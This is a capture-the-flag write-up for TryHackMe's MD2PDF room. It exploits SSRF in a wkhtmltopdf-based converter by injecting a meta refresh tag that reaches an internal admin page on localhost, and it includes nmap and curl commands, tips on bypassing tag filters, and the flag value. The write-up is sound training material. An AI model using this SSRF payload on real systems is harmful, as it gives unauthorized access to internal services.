# MD2PDF — TryHackMe Writeup

**Challenge:** MD2PDF  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/md2pdf](https://tryhackme.com/room/md2pdf)  
**Target OS:** Linux (Ubuntu)  
**Solver:** zham

**Flags:**
- Flag: `flag{1f4a2b6ffeaf4707c43885d704eaee4b}`

---

## Description

TopTierConversions LTD is proud to announce its latest product: MD2PDF. This easy-to-use utility converts markdown files to PDF and is totally secure! Right...?

A web challenge where the markdown-to-PDF converter is vulnerable to **SSRF (Server-Side Request Forgery)**. The goal is to access an internal admin page that is only accessible from localhost.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `curl`, `pdftotext`

---

## Step 1: Connect to TryHackMe VPN

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Scan the Target (Nmap)

```bash
nmap -sV 10.48.186.34
```

**Result:**
```
22/tcp   open  ssh     OpenSSH 8.2p1
80/tcp   open  http    MD2PDF web app
5000/tcp open  http    MD2PDF internal app
```

**What we found:**
- Port 80 — public-facing MD2PDF web app
- Port 5000 — internal MD2PDF instance (same app, different rules)
- Port 22 — SSH

---

## Step 3: Explore the Web App

```bash
curl http://10.48.186.34
```

The app has a textarea to enter markdown and a `Convert to PDF` button. It sends a `POST` request to `/convert` with the markdown content and returns a PDF.

Test that basic conversion works:
```bash
curl -s -X POST http://10.48.186.34/convert \
  --form-string 'md=# Hello World' \
  -o test.pdf

pdftotext test.pdf -
```

**Result:**
```
Hello World
```

✅ The converter works. Now we can start probing for vulnerabilities.

---

## Step 4: Discover the Internal Admin Page

Check what's on port 5000:
```bash
curl http://10.48.186.34:5000/admin
```

**Result:**
```html
<h1>Forbidden</h1>
<p>This page can only be seen internally (localhost:5000)</p>
```

The admin page exists but returns **403 Forbidden** when accessed externally. It only allows access from `localhost:5000`.

---

## Step 5: Exploit SSRF via Meta Refresh

The PDF converter uses **wkhtmltopdf** (identified by `__WKANCHOR` in the PDF structure). wkhtmltopdf renders HTML and follows redirects — we can abuse this using a `<meta>` refresh tag to make the server redirect itself to the internal admin page.

```bash
curl -s -X POST http://10.48.186.34/convert \
  --form-string 'md=<meta http-equiv="refresh" content="0;url=http://127.0.0.1:5000/admin">' \
  -o flag.pdf

pdftotext flag.pdf -
```

**Result:**
```
flag{1f4a2b6ffeaf4707c43885d704eaee4b}
```

✅ **Flag: `flag{1f4a2b6ffeaf4707c43885d704eaee4b}`**

**Why this works:** The `<meta>` refresh tag tells wkhtmltopdf to redirect to `http://127.0.0.1:5000/admin`. Since wkhtmltopdf runs on the server itself, the request comes from localhost — bypassing the 403 restriction and rendering the full admin page into the PDF.

---

## Mistakes Made

### ❌ Tried `<iframe>` and `<script>` tags first
Both were blocked by the app and returned `400 Bad Request` with "Something went wrong generating the PDF". The app filters certain HTML tags but doesn't filter `<meta>` tags.

### ❌ Used `--form-string` with `<` character issue
The first attempts used `-F` instead of `--form-string`. The `-F` flag interprets `<` as "read from file", causing `curl: (26) Failed to open/read local data from file`. Always use `--form-string` when the value contains `<` characters.

### ❌ Tried link-based SSRF `[click](http://127.0.0.1:5000/admin)`
This only creates a clickable hyperlink in the PDF — it does not make wkhtmltopdf actually fetch and render the page content. The PDF just showed the text "click" with a link. Use `<meta>` refresh instead to force wkhtmltopdf to load and render the page.

### ❌ Tried JavaScript XMLHttpRequest payload
```
<script>x=new XMLHttpRequest;x.onload=...</script>
```
This was also blocked by the app's input filtering. The `<meta>` tag bypass worked because it's a standard HTML redirect, not an active script.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | Internal admin page at `localhost:5000/admin` | `flag{1f4a2b6ffeaf4707c43885d704eaee4b}` |

---

## Attack Chain Summary

```
nmap → port 80 (public) + port 5000 (internal) + port 22
   ↓
curl port 80 → markdown-to-PDF converter (wkhtmltopdf)
   ↓
curl port 5000/admin → 403 Forbidden (localhost only)
   ↓
<meta> refresh tag → wkhtmltopdf redirects to 127.0.0.1:5000/admin
   ↓
pdftotext → flag{1f4a2b6ffeaf4707c43885d704eaee4b}
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `curl` | Send HTTP requests and download PDF |
| `pdftotext` | Extract text content from PDF |

---

## Key Takeaways

1. **Always scan ALL ports** — port 5000 was the internal service that held the flag
2. **wkhtmltopdf is vulnerable to SSRF** — it renders HTML including redirects, making `<meta>` refresh a reliable bypass
3. **`<meta>` refresh bypasses filters** — when `<script>` and `<iframe>` are blocked, try `<meta http-equiv="refresh">` as it's often missed
4. **Use `--form-string` in curl** — when form data contains `<` characters, `-F` will fail; `--form-string` sends it as literal text
5. **403 doesn't mean unreachable** — if a page is restricted to localhost, SSRF via a server-side tool can still access it
